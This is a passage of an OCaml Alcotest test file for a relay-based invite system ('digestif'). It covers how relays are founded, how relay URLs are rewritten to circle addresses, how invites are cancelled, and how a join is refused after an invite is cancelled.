        "the bytes are the document's canonical form" bytes (Jcs.encode j)
  | _ -> Alcotest.fail "a voucher is <document>.<signature>"

(* A transport answering a founding append by the relay's host: [answers] maps a host to its status
   and body, and every request is recorded with its headers. *)
let founding_transport answers =
  let seen = ref [] in
  let t : Relay_client.transport =
   fun ~meth ~url ~headers ~body:_ ->
    seen := (meth, url, headers) :: !seen;
    let host = Relay_url.voucher_host url in
    match List.assoc_opt host answers with
    | Some (status, body) -> Ok { Relay_client.status; body }
    | None -> Error "no such relay"
  in
  (t, seen)

let founding_answers () =
  let host = new_node () in
  ignore (ok (Node.init host ~phrase:(Phrase.generate ())));
  let inv =
    ok
      (Invite_node.found host ~add_relays:false ~admins ~name:"Hosted"
         ~relays:urls [])
  in
  Alcotest.(check (list string))
    "a founding against relays stores no base url" []
    (List.map (fun (r : Log.relay_row) -> r.url) (Log.relays host.log));
  let root = inv.dinner_hash in
  let signed = (Option.get (Log.find host.log root)).signed in
  let transport, seen =
    founding_transport
      [
        ("a.test", (201, Printf.sprintf {|{"relay_id":1,"hash":"%s"}|} root));
        ( "b.test",
          ( 429,
            {|{"code":"too_many_circles","message":"the next opens on 2026-12-01"}|}
          ) );
      ]
  in
  let answers = Founding.ask_all ~transport [] ~root signed urls in
  let address = Relay_url.address ~base:"https://a.test" ~root in
  Alcotest.(check (list (pair string string)))
    "the relay that took the root hosts it at the circle's address"
    [ ("https://a.test", address) ]
    (Founding.hosted answers);
  Alcotest.(check bool)
    "each was asked at the circle's address" true
    (List.for_all
       (fun (_, url, _) ->
         String.ends_with
           ~suffix:("/c/" ^ Relay_url.root_hex root ^ "/v0/envelopes")
           url)
       !seen);
  let line =
    Founding.answer_line ~base:"https://b.test" ~root
      (List.assoc "https://b.test" answers)
  in
  Alcotest.(check bool)
    "a refusal names its code and when it clears" true
    (Astring_contains.contains line "refused too_many_circles"
    && Astring_contains.contains line "2026-12-01");
  seen := [];
  ignore
    (Founding.ask ~transport ~voucher:"doc.sig" ~base:"https://a.test" ~root
       signed);
  Alcotest.(check (list (option string)))
    "the voucher travels in its header" [ Some "doc.sig" ]
    (List.map (fun (_, _, h) -> List.assoc_opt "Digestif-Voucher" h) !seen);
  (* An answer that names no refusal leaves the outcome unknown: the append is sent again, and a
     relay that committed the root before its answer was lost answers the repeat as a duplicate. *)
  let calls = ref 0 in
  let lost : Relay_client.transport =
   fun ~meth:_ ~url:_ ~headers:_ ~body:_ ->
    incr calls;
    if !calls = 1 then Ok { Relay_client.status = 500; body = "{}" }
    else
      Ok
        {
          Relay_client.status = 200;
          body = Printf.sprintf {|{"relay_id":1,"hash":"%s"}|} root;
        }
  in
  Alcotest.(check bool)
    "a lost answer asked again finds the circle hosted" true
    (Founding.ask ~transport:lost ~pause:0. ~base:"https://a.test" ~root signed
    = Founding.Hosted address);
  (* A refusal after an unknown outcome does not show the root absent: a rate limit is answered
     before the relay looks for the root, so the outcome stays unknown. *)
  let calls = ref 0 in
  let throttled : Relay_client.transport =
   fun ~meth:_ ~url:_ ~headers:_ ~body:_ ->
    incr calls;
    if !calls = 1 then Error "connection reset"
    else
      Ok
        {
          Relay_client.status = 429;
          body = {|{"code":"rate_limited","message":"slow down"}|};
        }
  in
  let answers =
    Founding.ask_all ~transport:throttled ~pause:0. [] ~root signed
      [ "https://a.test" ]
  in
  Alcotest.(check (list string))
    "a refusal after a lost answer leaves the outcome unknown"
    [ "https://a.test" ]
    (List.map fst (Founding.unknown answers));
  let silent : Relay_client.transport =
   fun ~meth:_ ~url:_ ~headers:_ ~body:_ -> Error "no answer"
  in
  let answers =
    Founding.ask_all ~transport:silent ~pause:0. [] ~root signed
      [ "https://a.test" ]
  in
  Alcotest.(check (list string))
    "a relay that never answers leaves the outcome unknown, not refused"
    [ "https://a.test" ]
    (List.map fst (Founding.unknown answers));
  Alcotest.(check (list string))
    "and hosts nothing" []
    (List.map fst (Founding.hosted answers))

let relay_rewritten () =
  let n = new_node () in
  ignore (ok (Node.init n ~phrase:(Phrase.generate ())));
  Node.set_root n root_a;
  List.iter (Log.add_relay n.log) urls;
  Log.set_cursor n.log "https://a.test" 7;
  Log.add_sighting n.log ~relay:"https://a.test" ~relay_id:7 ~hash:"sha256:x"
    ~received_at:None;
  let transport, _ =
    founding_transport
      [
        ( "a.test",
          ( 200,
            {|{"relay_version":"0.2.0","mailer":false,"hosting":true,"home":null,"last_unprefixed_at":null}|}
          ) );
        ("b.test", (404, {|{"code":"malformed","message":"no route"}|}));
      ]
  in
  let moved = Relay_addresses.rewrite ~transport n in
  let address = Relay_url.address ~base:"https://a.test" ~root:root_a in
  Alcotest.(check (list (pair string string)))
    "a relay that hosts many circles is read at the circle's address"
    [ ("https://a.test", address) ]
    moved;
  Alcotest.(check (list (pair string int)))
    "its cursor carried, and a relay that does not stays as it is"
    [ (address, 7); ("https://b.test", 0) ]
    (List.map (fun (r : Log.relay_row) -> (r.url, r.cursor)) (Log.relays n.log));
  Alcotest.(check (list string))
    "its sightings carried" [ address ]
    (List.map (fun (r, _, _) -> r) (Log.sightings n.log "sha256:x"));
  Alcotest.(check (list (pair string string)))
    "an address is never asked again" []
    (Relay_addresses.rewrite ~transport n
    |> List.filter (fun (f, _) -> f = address));
  (* A relay message named the address first: the two rows become one, at the further cursor. *)
  Log.add_relay n.log "https://c.test";
  Log.set_cursor n.log "https://c.test" 3;
  let c = Relay_url.address ~base:"https://c.test" ~root:root_a in
  Log.add_relay n.log c;
  Log.set_cursor n.log c 5;
  Log.rename_relay n.log ~from:"https://c.test" ~to_:c;
  Alcotest.(check (list (pair string int)))
    "merged at the further cursor"
    [ (c, 5) ]
    (List.filter_map
       (fun (r : Log.relay_row) ->
         if Relay_url.base_of r.url = "https://c.test" then
           Some (r.url, r.cursor)
         else None)
       (Log.relays n.log))

let join_reads_the_address () =
  let address = Relay_url.address ~base:"https://a.test" ~root:root_a in
  Alcotest.(check (list string))
    "a guest reads each relay the root lists at the circle's address"
    [ address; Relay_url.address ~base:"https://b.test" ~root:root_a ]
    (Join.relays_at ~circle:(Some address) urls);
  Alcotest.(check (list string))
    "a relay serving one circle names none, and its url is the circle's" urls
    (Join.relays_at ~circle:None urls)

(* DIG-876: the host cancels an invite the admins signed before anyone joins with it. The invite
   key signs the invite_cancel, every relay takes it, the keystore drops the secret, the ledger
   records it cancelled, and no join on it is admitted afterward, by a relay or by this node. *)
let signed_invite () =
  let host, _, inv, _, net = host_circle () in
  let roman =
    { Dinner.name = "Roman Cherkasov"; email = "roman@example.com" }
  in
  let invite_key = ok (Approved_invite.new_invite_key host) in
  let subject, body =
    Invite_email.template ~circle_label:"AI Dinner 2" ~host_name:"Mike"
      ~guest_name:roman.name ~message:"Come and see."
  in
  let document =
    Approved_invite.document
      {
        circle = inv.dinner_hash;
        created_at = "2026-12-10T15:00:00.000Z";
        guest = roman;
        role = "admin";
        invite_key;
        subject;
        body;
        replaces = None;
      }
  in
  let id, _ = ok (Node.write host ~kind:"approval" (`Assoc [])) in
  let signed =
    {
      Approval.id;
      kind = Invite;
      document;
      signatures = [ { Approval.key = "ed25519:mike"; signature = "sig-a" } ];
    }
  in
  let dinner_hash =
    match ok (Approved_invite.take_effect host signed) with
    | Wrote { dinner_hash; _ } -> dinner_hash
    | _ -> Alcotest.fail "the starting node writes the dinner"
  in
  ignore (ok (Invite_node.sync ~transport:net host));
  let code =
    {
      Invite_code.relay = "https://a.test";
      secret = ok (Approved_invite.invite_secret host invite_key);
    }
  in
  (host, net, invite_key, code, dinner_hash)

let hand_built_join ~code ~dinner_hash =
  let identity = Crypto.generate_signing_key ()
  and device = Crypto.generate_signing_key () in
  ( identity,
    Join.envelope
      ~now:(Option.get (Ptime.of_float_s (Unix.gettimeofday ())))
      ~code
      (Join.body ~dinner_hash ~code ~identity ~device) )

let cancelled_invite () =
  let host, net, invite_key, code, dinner_hash = signed_invite () in
  (* Cancelled: the envelope is the invite key's, the ledger says so, the secret is gone. *)
  let c = ok (Invite_cancel.cancel host ~invite_key) in
  Alcotest.(check string)
    "signed by the invite key" invite_key c.signed.envelope.author;
  Alcotest.(check string)
    "an invite_cancel" "invite_cancel" c.signed.envelope.kind;
  (match c.record.state with
  | Cancelled _ -> ()
  | _ -> Alcotest.fail "the record reads cancelled");
  (match
     List.find
       (fun (r : Host_watch.record) -> r.invite_key = invite_key)
       (ok (Host_watch.load host.dir))
   with
  | { state = Cancelled _; _ } -> ()
  | _ -> Alcotest.fail "the saved ledger reads cancelled");
  Alcotest.(check bool)
    "the keystore no longer holds the secret half" true
    (ok (host.keystore.get (Approved_invite.secret_name invite_key)) = None);
  List.iter
    (fun (relay, result) ->
      Alcotest.(check bool)
        (relay ^ " took the cancel")
        true (Result.is_ok result))
    (Invite_cancel.append_everywhere ~transport:net host c);
  (* A second cancel is refused, and writes nothing. *)
  Alcotest.(check bool)
    "a second cancel is refused" true
    (Result.is_error (Invite_cancel.cancel host ~invite_key));
  (* The guest's join is refused: the bootstrap read no longer answers. *)
  let guest = new_node () in
  Alcotest.(check bool)
    "the guest cannot join" true
    (Result.is_error
       (Invite_node.join ~transport:net guest ~code ~phrase:(Phrase.generate ())));
  (* Nor does a join built by hand, past the bootstrap read, get in: every relay refuses it, and
     this node's own fold does not admit it. *)
  let identity, join = hand_built_join ~code ~dinner_hash in
  List.iter
    (fun url ->
      Alcotest.(check bool)
        (url ^ " refuses the join")
        true
        (Result.is_error (Relay_client.append net ~base:url ~key:None join)))
    urls;
  let join_hash = ok (Node.import host join) in
  let fold = Node.fold host in
  Alcotest.(check bool)
    "this node's fold refuses it" true
    (List.mem_assoc join_hash fold.rejected);
  Alcotest.(check bool)
    "nobody was admitted" true
    (Fold.find fold (Keys.public identity) = None);
  (* The invite list says what became of it. *)
  match Invite_cancel.find_open (ok (Host_watch.load host.dir)) invite_key with
  | Error _ -> ()
  | Ok _ -> Alcotest.fail "a cancelled invite is no longer open"

(* DIG-896: a join this node's log holds but the watcher has not observed yet leaves the ledger Open
   while the fold has spent the invite. The cancel is refused: nothing is signed or stored, the
   secret stays, and the ledger still reads Open for the watcher to record the join. *)
let cancel_after_unwatched_join () =
  let host, _, invite_key, code, dinner_hash = signed_invite () in
  let identity, join = hand_built_join ~code ~dinner_hash in
  ignore (ok (Node.import host join));
  Alcotest.(check bool)
    "the fold admitted the guest" true
    (Fold.find (Node.fold host) (Keys.public identity) <> None);
  (match Invite_cancel.cancel host ~invite_key with
  | Ok _ -> Alcotest.fail "a cancel after a join was reported as done"
  | Error m ->
      Alcotest.(check bool)
        "it says the guest joined" true
        (Astring_contains.contains m "already joined"));
  Alcotest.(check int)
    "no invite_cancel was stored" 0
    (List.length (Log.of_kind host.log "invite_cancel"));
  Alcotest.(check bool)
    "the keystore still holds the secret half" true
    (ok (host.keystore.get (Approved_invite.secret_name invite_key)) <> None);
  match
    List.find
      (fun (r : Host_watch.record) -> r.invite_key = invite_key)
      (ok (Host_watch.load host.dir))
  with
  | { state = Open; _ } -> ()
  | _ -> Alcotest.fail "the saved ledger still reads open"

let () =
  Ci_alcotest.run "digestif-invite-flow"
    [
      ( "invite",
        [
          Alcotest.test_case "host, guest, watcher, revoke" `Quick flow;
          Alcotest.test_case "an invite the host cancels" `Quick
            cancelled_invite;
          Alcotest.test_case "a cancel after a join the watcher has not seen"
            `Quick cancel_after_unwatched_join;
          Alcotest.test_case "a ledger record that does not parse" `Quick
            unreadable_ledger_record;
          Alcotest.test_case "a ledger file that does not parse" `Quick
            unreadable_ledger_file;
          Alcotest.test_case "a join stored while the ledger is unreadable"
            `Quick join_while_ledger_unreadable;
          Alcotest.test_case "a second identity while the ledger is unreadable"
            `Quick second_identity_while_ledger_unreadable;
          Alcotest.test_case "a join on a record that does not parse" `Quick
            join_on_unreadable_record;
          Alcotest.test_case "a second identity while no record parses" `Quick
            second_identity_while_no_record_parses;
          Alcotest.test_case "the cursor rides on the records" `Quick
            cursor_kept_in_a_list;
          Alcotest.test_case "codes no open invite names" `Quick refused;
          Alcotest.test_case "every circle's node under one parent" `Quick
            circles_under_one_parent;
          Alcotest.test_case "a parent holding anything but nodes" `Quick
            circles_parent_holds_only_nodes;
          Alcotest.test_case "a circle founded with no dinner and no guests"
            `Quick found_alone;
          Alcotest.test_case "ask store" `Quick asks_store;
          Alcotest.test_case "an ask that never lapses" `Quick asks_never_lapse;
          Alcotest.test_case "url handler" `Quick url_handler;
          Alcotest.test_case "an invite the admins signed" `Quick
            approved_invite;
          Alcotest.test_case "the signed email's marks" `Quick
            approved_email_marks;
        ] );
      ( "founding",
        [
          Alcotest.test_case "a circle's address on a relay" `Quick
            circle_addresses;
          Alcotest.test_case "the founding voucher" `Quick voucher_signs;
          Alcotest.test_case "each relay asked, hosted or refused" `Quick
            founding_answers;
          Alcotest.test_case "stored relay urls rewritten to the address" `Quick
            relay_rewritten;
          Alcotest.test_case "a guest reads the circle's address" `Quick
            join_reads_the_address;
        ] );
      ( "setup",
        [
          Alcotest.test_case "the join, then a re-run" `Quick setup_joins;
          Alcotest.test_case "a node that created its circle" `Quick
            setup_creator;
          Alcotest.test_case "stops with nothing spent" `Quick
            setup_stops_unspent;
          Alcotest.test_case "a typed path" `Quick setup_typed_path;
          Alcotest.test_case "resumes after a relay failure" `Quick
            setup_resumes_after_a_relay_failure;
          Alcotest.test_case "a failed chat asks for another agent" `Quick
            setup_chat_fails;
          Alcotest.test_case "setup ends on a line saying the window can close"
            `Quick setup_ends_closeable;
          Alcotest.test_case "the phrase's words" `Quick setup_words;
          Alcotest.test_case "an agent's two runs" `Quick agent_runs;
          Alcotest.test_case "what the machine needs" `Quick machine_check;
        ] );
    ]
